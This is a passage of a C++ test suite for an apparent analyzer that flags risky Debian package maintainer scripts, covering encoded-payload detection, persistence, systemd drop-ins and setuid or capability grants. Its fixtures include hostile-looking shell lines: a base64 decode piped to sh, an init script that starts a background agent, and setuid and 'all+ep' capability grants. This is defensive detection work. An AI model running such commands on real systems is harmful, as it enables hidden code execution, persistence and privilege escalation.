    for (const auto& [magic, name] : headers) {
      for (const std::size_t width : {std::size_t{60}, std::size_t{64}, std::size_t{76}}) {
        INFO(name << " width " << width);
        const auto run = analyze_script("base64 -d > /tmp/x <<'EOF'\n" +
                                        wrapped(magic + noise, width) + "EOF\n");
        REQUIRE(count_of(run, kRuleHighEntropy) == 1);
        CHECK(run.first(kRuleHighEntropy)->evidence.ends_with(", " + name + " header"));
      }
    }
    // base32 (GNU base32 also wraps at 76 columns).
    const auto run = analyze_script("base32 -d > /tmp/x <<'EOF'\n" +
                                    wrapped(std::string("\x1f\x8b\x08\x00", 4) + noise, 76, true) +
                                    "EOF\n");
    INFO(run.dump());
    REQUIRE(count_of(run, kRuleHighEntropy) == 1);
    CHECK(run.first(kRuleHighEntropy)->evidence.ends_with(", gzip header"));
  }
  SECTION("decode-to-exec stays CRITICAL, independently of the entropy check") {
    const auto run = analyze_script("base64 -d << EOF | sh\n" + wrapped(noise, 76) + "EOF\n");
    INFO(run.dump());
    CHECK(run.severity(kRuleDecodeExec) == Severity::Critical);
    CHECK(count_of(run, kRuleHighEntropy) <= 1);
  }
  SECTION("other layouts are not joined, and still give one finding per literal") {
    const auto run = analyze_script("base64 -d > /tmp/x <<'EOF'\n" + wrapped(noise, 70) + "EOF\n");
    INFO(run.dump());
    REQUIRE(count_of(run, kRuleHighEntropy) == 1);
    CHECK(run.first(kRuleHighEntropy)->evidence.starts_with("70-byte literal with "));
  }
  SECTION("separate literals are reported separately; a repeated blob once") {
    const std::string other = corpus::pseudo_random(40 * 57, 8);
    const auto two = analyze_script("base64 -d > /tmp/a <<'EOF'\n" + wrapped(noise, 76) +
                                    "EOF\nbase64 -d > /tmp/b <<'EOF'\n" + wrapped(other, 76) +
                                    "EOF\n");
    CHECK(count_of(two, kRuleHighEntropy) == 2);
    const auto same = analyze_script("base64 -d > /tmp/a <<'EOF'\n" + wrapped(noise, 76) +
                                     "EOF\nbase64 -d > /tmp/b <<'EOF'\n" + wrapped(noise, 76) +
                                     "EOF\n");
    CHECK(count_of(same, kRuleHighEntropy) == 1);
  }
  SECTION("text that is not encoded data stays silent") {
    std::string prose;
    for (int i = 0; i < 40; ++i) {
      prose += "Thisisaverylongwordwithoutanyspacesthatrepeatsitselfoverandoverandoveragainxx\n";
    }
    CHECK_FALSE(analyze_script("cat > /tmp/x <<'EOF'\n" + prose + "EOF\n").has(kRuleHighEntropy));
    std::string hex;
    for (int i = 0; i < 40; ++i) {
      hex += std::string(64, "0123456789abcdef"[i % 16]) + "\n";
    }
    CHECK_FALSE(analyze_script("cat > /tmp/x <<'EOF'\n" + hex + "EOF\n").has(kRuleHighEntropy));
  }
}

TEST_CASE("Same-directory renames of the package's own file are inert (1.0.1 C2)",
          "[ast][persist][c2]") {
  ScriptOptions procps;
  procps.package = "procps";
  // procps postrm, abort-upgrade: restore the old conffile name.
  CHECK_FALSE(analyze_script("f=/etc/init.d/procps\nmv \"$f\" \"$f.sh\"\n", procps)
                  .has("AST-PERSIST-012"));
  CHECK_FALSE(analyze_script("mv /etc/init.d/procps.sh /etc/init.d/procps\n", procps)
                  .has("AST-PERSIST-012"));
  CHECK_FALSE(analyze_script("cp /etc/init.d/procps /etc/init.d/procps.bak\n", procps)
                  .has("AST-PERSIST-012"));
  // Not inert: new content, another directory, another name, another package,
  // more than one suffix.
  CHECK(analyze_script("cat > /etc/init.d/procps <<EOF\n#!/bin/sh\n/usr/local/bin/agent &\nEOF\n",
                       procps)
            .severity("AST-PERSIST-012") == Severity::High);
  CHECK(analyze_script("mv /var/tmp/procps /etc/init.d/procps.sh\n", procps)
            .severity("AST-PERSIST-012") == Severity::High);
  CHECK(analyze_script("mv /etc/init.d/procps /etc/init.d/agent.sh\n", procps)
            .severity("AST-PERSIST-012") == Severity::High);
  CHECK(analyze_script("mv /etc/init.d/procps /etc/init.d/procps.sh\n")  // packguard-fixture
            .severity("AST-PERSIST-012") == Severity::High);
  CHECK(analyze_script("mv /etc/init.d/procps /etc/init.d/procps.sh.x\n", procps)
            .severity("AST-PERSIST-012") == Severity::High);
  CHECK(analyze_script("mv /etc/init.d/procps /etc/init.d/procps.s-h\n", procps)
            .severity("AST-PERSIST-012") == Severity::High);
}

TEST_CASE("An instance of a shipped template unit is the package's own (1.0.1 C3)",
          "[ast][systemd][c3]") {
  ScriptOptions o;
  o.package = "systemd";
  o.shipped = {"/usr/lib/systemd/system/getty@.service"};
  CHECK_FALSE(analyze_script("systemctl enable getty@tty1.service\n", o).has(kRuleSystemd));
  CHECK_FALSE(analyze_script("systemctl enable getty@tty1\n", o).has(kRuleSystemd));
  // The template is looked up in the payload, never inferred from the name.
  ScriptOptions none;
  none.package = "tp-template-foreign";
  CHECK(analyze_script("systemctl enable getty@tty1.service\n", none).severity(kRuleSystemd) ==
        Severity::Medium);
  ScriptOptions other_type = o;
  other_type.shipped = {"/usr/lib/systemd/system/getty@.socket"};
  CHECK(analyze_script("systemctl enable getty@tty1.service\n", other_type)
            .severity(kRuleSystemd) == Severity::Medium);
  ScriptOptions other_name = o;
  other_name.shipped = {"/usr/lib/systemd/system/console@.service"};
  CHECK(analyze_script("systemctl enable getty@tty1.service\n", other_name)
            .severity(kRuleSystemd) == Severity::Medium);
}

TEST_CASE("Drop-ins for the package's own shipped units (1.0.1 C4)", "[ast][systemd][c4]") {
  const auto dropin = [](const std::string& dir, const std::string& unit,
                         const std::string& file = "override.conf") {
    return "mkdir -p " + dir + unit + ".d\nprintf '[Service]\\nType=notify\\n' > " + dir + unit +
           ".d/" + file + "\n";
  };
  ScriptOptions own;
  own.shipped = {"/usr/lib/systemd/system/packguard-fixture.service"};
  CHECK(analyze_script(dropin("/run/systemd/system/", "packguard-fixture.service"), own)
            .severity(kRuleSystemd) == Severity::Info);
  CHECK(analyze_script(dropin("/etc/systemd/system/", "packguard-fixture.service"), own)
            .severity(kRuleSystemd) == Severity::Low);
  // dbus-broker: a core unit, but shipped by this very package.
  ScriptOptions broker;
  broker.package = "dbus-broker";
  broker.shipped = {"/lib/systemd/system/dbus-broker.service"};
  const auto run = analyze_script(
      dropin("/run/systemd/system/", "dbus-broker.service", "debian-type-override.conf"), broker);
  INFO(run.dump());
  CHECK(run.severity(kRuleSystemd) == Severity::Info);
  // A drop-in for an instance of a shipped template.
  ScriptOptions tmpl;
  tmpl.shipped = {"/usr/lib/systemd/system/agent@.service"};
  CHECK(analyze_script(dropin("/etc/systemd/system/", "agent@tty1.service"), tmpl)
            .severity(kRuleSystemd) == Severity::Low);
  // Units the package does not ship keep their severities.
  CHECK(analyze_script(dropin("/etc/systemd/system/", "ssh.service"), own).severity(kRuleSystemd) ==
        Severity::High);  // core unit of another package
  CHECK(analyze_script(dropin("/etc/systemd/system/", "updater.service"), own)
            .severity(kRuleSystemd) == Severity::High);
  CHECK(analyze_script(dropin("/run/systemd/system/", "packguard-fixture.service"))
            .severity(kRuleSystemd) == Severity::Medium);  // named after it, but not shipped
  // Only *.conf files directly in the drop-in directory; hidden files stay HIGH.
  CHECK(analyze_script(dropin("/etc/systemd/system/", "packguard-fixture.service", "notes.txt"),
                       own)
            .severity(kRuleSystemd) == Severity::Medium);
  CHECK(analyze_script(dropin("/etc/systemd/system/", "packguard-fixture.service", ".x.conf"), own)
            .severity(kRuleSystemd) == Severity::High);
}

TEST_CASE("dpkg-statoverride grants and setcap double counting (1.0.1 R1-R3)",
          "[ast][rules][r1]") {
  // R1: setuid granted at configure time.
  CHECK(analyze_script("dpkg-statoverride --update --add root root 4755 /usr/lib/x/helper\n")
            .severity("AST-SEC-013") == Severity::High);
  CHECK(analyze_script("dpkg-statoverride --add root messagebus 4754 "
                       "/usr/lib/dbus-1.0/dbus-daemon-launch-helper\n")
            .has("AST-SEC-013"));
  CHECK(analyze_script("dpkg-statoverride --update --add root root 04755 /var/lib/x/.cache\n")
            .has("AST-SEC-013"));
  // R2: setgid only (cron's crontab) is LOW, not AST-SEC-013.
  const auto cron =
      analyze_script("dpkg-statoverride --update --add root crontab 2755 /usr/bin/crontab\n");
  CHECK(cron.severity("AST-SEC-022") == Severity::Low);
  CHECK_FALSE(cron.has("AST-SEC-013"));
  // No privilege bits, or no --add: silent.
  for (const char* script :
       {"dpkg-statoverride --update --add root _chrony 0640 /etc/chrony/chrony.keys\n",
        "dpkg-statoverride --list /usr/bin/crontab\n",
        "dpkg-statoverride --remove /usr/bin/crontab\n"}) {
    INFO(script);
    const auto run = analyze_script(script);
    CHECK_FALSE(run.has("AST-SEC-013"));
    CHECK_FALSE(run.has("AST-SEC-022"));
  }
  // R3: a dangerous capability is AST-SEC-014 only; benign ones stay AST-SEC-015.
  const auto iproute2 =
      analyze_script("setcap cap_dac_override,cap_bpf,cap_net_admin=ep /usr/bin/ip\n");
  CHECK(count_of(iproute2, "AST-SEC-014") == 1);
  CHECK(count_of(iproute2, "AST-SEC-015") == 0);
  const auto ping = analyze_script("setcap cap_net_raw+p /usr/bin/ping\n");
  CHECK(ping.severity("AST-SEC-015") == Severity::Low);
  CHECK_FALSE(ping.has("AST-SEC-014"));
  CHECK(analyze_script("setcap CAP_NET_BIND_SERVICE=+ep /usr/bin/x\n").has("AST-SEC-015"));
  for (const char* dangerous : {"setcap cap_setuid+ep /x\n", "setcap all+ep /x\n",
                                "setcap =ep /x\n", "setcap CAP_SYS_ADMIN+ep /x\n"}) {
    INFO(dangerous);
    const auto run = analyze_script(dangerous);
    CHECK(run.has("AST-SEC-014"));
    CHECK_FALSE(run.has("AST-SEC-015"));
  }
}
